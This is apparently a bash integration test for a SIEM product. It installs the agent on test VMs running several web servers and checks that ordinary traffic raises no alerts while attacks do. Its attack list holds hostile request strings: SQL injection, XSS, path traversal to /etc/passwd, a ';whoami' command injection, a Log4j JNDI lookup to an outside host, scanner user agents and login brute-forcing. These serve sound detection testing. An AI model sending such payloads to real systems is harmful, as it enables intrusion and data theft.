#!/usr/bin/env bash
# Follows "Watch a web server" in README.md on two fresh machines, with the command exactly
# as it is written there:
#   server  runs the SIEM and a web server in a container, which writes to the journal
#   shop    runs nginx, Apache and Caddy
# Ordinary visits must cause no alert, and attacks on each of the four web servers have to. At
# the end, each request must be stored exactly once, also after the logs were rotated.
# Usage: test/install/web.sh   (after make release)
set -euo pipefail

cd "$(dirname "$0")/../.."
source test/vm/vm.sh
trap vm_stop_all EXIT
trap "exit 1" INT TERM
release="$(ls -t dist/sentrix-*.tar.gz | head -1)"
echo "testing $release"

fail() { echo "FAILED: $*"; exit 1; }
step() { echo; echo "=== $* (after $SECONDS s)"; }

step "install the SIEM, and three web servers on another machine"
vm_image debian
address=192.168.77.10 shop=192.168.77.31
VM_MEMORY=3840 VM_LAN="$address/24" vm_start server internet
vm_copy server "$release" .
vm server 'tar -xzf sentrix-*.tar.gz && cd sentrix-*/ && sudo ./install.sh --address '"$address"' --admin maya --web local </dev/null &&
  sudo docker run --quiet --detach --name frontend --log-driver journald --publish 8081:80 nginx:1.30-alpine' >"$VM_DIR/server.out" 2>&1 &
installing=$!
VM_MEMORY=1024 VM_LAN="$shop/24" vm_start shop internet
vm shop 'sudo bash -euo pipefail' >"$VM_DIR/shop.out" 2>&1 <<'DO' || { tail "$VM_DIR/shop.out"; fail "no web servers on shop"; }
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq </dev/null
mkdir -p /etc/systemd/system/apache2.service.d
apt-get install -y -qq nginx caddy logrotate </dev/null
systemctl stop nginx caddy
apt-get install -y -qq apache2 </dev/null
sed -i 's/^Listen 80$/Listen 8080/' /etc/apache2/ports.conf
printf '%s\n' '<VirtualHost *:8080>' 'DocumentRoot /var/www/html' '</VirtualHost>' >/etc/apache2/sites-available/000-default.conf
printf '%s\n' ':8082 {' 'log' 'root * /var/www/html' 'file_server' '}' >/etc/caddy/Caddyfile
# A login that refuses everybody, as the interface of an application may do
printf '%s\n' 'location = /api/login { return 401; }' >/etc/nginx/snippets/login.conf
sed -i '0,/server_name _;/s||server_name _; include snippets/login.conf;|' /etc/nginx/sites-available/default
echo 'DB_PASSWORD=invented' >/var/www/html/.env
chmod 644 /var/www/html/.env
systemctl restart apache2 nginx caddy
DO
wait "$installing" || { tail -20 "$VM_DIR/server.out"; fail "the server isn't installed"; }
# Both read the query from standard input, so that its quotes need no care.
psql() { vm server "sudo docker exec -i siem-postgres-1 psql -U siem -AtX -F ' | '" <<<"$1"; }
events() { vm server "sudo docker exec -i siem-clickhouse-1 sh -c 'export CLICKHOUSE_PASSWORD; clickhouse client --user \"\$CLICKHOUSE_USER\" --database \"\$CLICKHOUSE_DB\"'" <<<"$1"; }

step "follow the README"
begin="$(date +%s)" # a log of a web server has whole seconds only
command="$(awk '/^##+ / { on = $0 == "### Watch a web server" } /^```/ { code = 0 } on && code; on && $0 == "```sh" { code = 1 }' README.md)"
[[ "$command" == "sudo sh sentrix-agent-linux.sh --web" ]] || fail "the README has another command: $command"
vm server "sudo siem-admin agent package linux --address $address" >/dev/null
vm server 'cat sentrix-agent-linux.sh' >"$VM_DIR/sentrix-agent-linux.sh"
vm_copy shop "$VM_DIR/sentrix-agent-linux.sh" .
run() { # computer, and what it must print
  local name="$1" token text
  shift
  token="$(vm server 'sudo siem-admin token create 2>/dev/null' | sed -n 's/^Token: *//p')"
  vm "$name" "echo '$token' | script -qec '$command' /dev/null" >"$VM_DIR/$name.out" 2>&1 || { cat "$VM_DIR/$name.out"; fail "it ended with an error on $name"; }
  sed "s/^/$name: /" "$VM_DIR/$name.out"
  for text in "$@"; do grep -qF -- "$text" "$VM_DIR/$name.out" || fail "$name doesn't say: $text"; done
}
run server "Done: siem-agent " "NOTE: Docker writes the logs of containers where the agent can't read them (json-file)" "NOTE: there is no access log of nginx, Apache or Caddy in the usual places"
run shop "Done: siem-agent " "from: /var/log/nginx/access.log /var/log/apache2/access.log /var/log/apache2/other_vhosts_access.log"
run shop "Updated: siem-agent " "from: /var/log/nginx/access.log"
vm shop 'cat /etc/siem-agent/agent.json'

# Each of them gets the same requests from the other machine.
declare -A servers=([nginx]="shop $shop:80" [apache]="shop $shop:8080" [caddy]="shop $shop:8082" [container]="server $address:8081")
from() { case "$1" in container) echo shop ;; *) echo server ;; esac }
sent=0
visit() { # web server, file with the options of curl for one request in each line
  local target="${servers[$1]#* }"
  vm "$(from "$1")" "while read -r path rest; do eval curl --silent --globoff --path-as-is --output /dev/null \$rest \"'http://$target\$path'\" || true; done" <"$2"
}
# Waits until the last request to each web server is stored and was searched by the rules.
settle() {
  local name mark="/mark-$RANDOM" stored
  echo "$mark" >"$VM_DIR/mark"
  for name in "${!servers[@]}"; do visit "$name" "$VM_DIR/mark"; done
  for _ in {1..90}; do
    stored="$(events "SELECT uniqExact(event_id) FROM events WHERE event_category = 'web' AND attributes['url.path'] = '$mark'")"
    [[ "$stored" != 4 ]] || break
    sleep 1
  done
  [[ "$stored" == 4 ]] || fail "only $stored of 4 web servers have sent their last request"
  stored="$(psql 'SELECT now()')"
  for _ in {1..150}; do
    [[ "$(psql "SELECT min(checkpoint) > '$stored' FROM rule_state JOIN rules USING (rule_id) WHERE enabled AND format <> 'health'")" != t ]] || return 0
    sleep 1
  done
  fail "the rules didn't search the events within 150 s"
}
alerts() { # since; one line per alert, with the computer
  psql "SELECT DISTINCT group_fields->>'host.name', level, title FROM alerts JOIN alert_evidence USING (alert_id) WHERE event_time >= to_timestamp($1) ORDER BY 1, 3"
}

step "ordinary visits"
{
  for i in {1..40}; do printf '%s\n' "/?page=$i" "/index.html?q=credit+union+selection&n=$i" "/search?q=O%27Brien%20and%20sons"; done
  printf '%s\n' "/missing.png" "/favicon.ico" "/?utm_campaign=%7B%7Bcampaign.name%7D%7D" "/?redirect=%2Fhome%2Falice" "/img/..%20dots.png" "/list?order=name%20or%20id"
} >"$VM_DIR/visits"
for name in "${!servers[@]}"; do visit "$name" "$VM_DIR/visits" & done; wait $(jobs -p | grep -v -e "^${VM_PID[server]}$" -e "^${VM_PID[shop]}$")
settle
found="$(alerts "$begin")"
echo "alerts: ${found:-none}"
[[ -z "$found" ]] || fail "the installation or ordinary visits caused an alert"

step "rotate the logs while visitors come"
vm shop 'sudo logrotate --force /etc/logrotate.d/nginx && sudo logrotate --force /etc/logrotate.d/apache2; ls -l /var/log/nginx /var/log/apache2'

step "attacks"
begin="$(date +%s)" # a log of a web server has whole seconds only
{
  printf '%s\n' "/item?id=1%20%55NION%20%53ELECT%201,2" "/item?id=1%2527%2520OR%25201%253D1" "/p?q=%253Cscript%253Ealert(1)" "/.env" "/ping?host=127.0.0.1%3Bwhoami" \
    "/x?f=..%2f..%2f..%2fetc%2fpasswd" "/ --user-agent 'sqlmap/1.9.12'" "/ --user-agent '\${jndi:ldap://203.0.113.7/a}'" "/?rest_route=/batch/v1 --user-agent wp2shell --data a=b"
  for i in {1..25}; do echo "/admin$i.php"; done
  for i in {1..22}; do echo "/wp-login.php --data log=admin&pwd=$i"; done
  for i in {1..12}; do echo "/api/login --data user=admin"; done
} | sed "s/--data \(.*\)\$/--data '\1'/" >"$VM_DIR/attacks"
for name in "${!servers[@]}"; do visit "$name" "$VM_DIR/attacks" & done; wait $(jobs -p | grep -v -e "^${VM_PID[server]}$" -e "^${VM_PID[shop]}$")
settle
alerts "$begin" | tee "$VM_DIR/alerts"
common="Command or code in a web request
Log4j RCE CVE-2021-44228 in Fields
Path Traversal Exploitation Attempts
SQL injection attempt
Suspicious User-Agents Related To Recon Tools
Web scan
WordPress Wp2shell Exploitation Tool User-Agent"
for name in server shop; do
  while read -r title; do grep -q "^$name | .* | $title$" "$VM_DIR/alerts" || fail "no alert \"$title\" about $name"; done <<<"$common"
done
# Only these servers answer so that the rules can tell.
for title in "Web server delivered a sensitive file" "Web password guessing"; do grep -q "^shop | .* | $title$" "$VM_DIR/alerts" || fail "no alert \"$title\" about shop"; done
# The evidence has to come from every web server.
psql "SELECT DISTINCT event_id FROM alerts JOIN alert_evidence USING (alert_id) WHERE title = 'SQL injection attempt'" >"$VM_DIR/evidence"
events "SELECT source_type, attributes['container.name'], uniqExact(event_id) FROM events WHERE toString(event_id) IN ('$(paste -sd' ' "$VM_DIR/evidence" | sed "s/ /','/g")') GROUP BY 1, 2 ORDER BY 1" | tee "$VM_DIR/sources"
[[ "$(wc -l <"$VM_DIR/sources")" == 4 ]] || [[ "$(cut -f1 "$VM_DIR/sources" | paste -sd' ')" == "apache.access journald journald nginx.access" ]] || fail "the attacks weren't found in all four logs"

step "compare the logs with what is stored"
in_logs="$(vm shop 'sudo sh -c "cat /var/log/nginx/access.log* /var/log/apache2/*access.log*"' | grep -c HTTP/1)"
for _ in {1..30}; do
  stored="$(events "SELECT uniqExact(event_id), count() - uniqExact(event_id), countIf(parse_status != 'ok') FROM events WHERE host_name = 'shop' AND source_type IN ('nginx.access', 'apache.access')")"
  [[ "$stored" != "$in_logs"$'\t'* ]] || break
  sleep 1
done
echo "nginx and Apache: $in_logs requests in the logs, stored, doubled and not understood: $stored"
[[ "$stored" == "$in_logs"$'\t'*$'\t'0 ]] || fail "the numbers differ"
wanted=$(($(wc -l <"$VM_DIR/visits") + $(wc -l <"$VM_DIR/attacks") + 2))
for name in server shop; do
  stored="$(events "SELECT uniqExact(event_id) FROM events WHERE host_name = '$name' AND source_type = 'journald' AND event_category = 'web'")"
  echo "$name, in the journal: $wanted requests sent, $stored stored"
  [[ "$stored" == "$wanted" ]] || fail "the numbers differ"
done
echo
echo "PASSED after $SECONDS s"
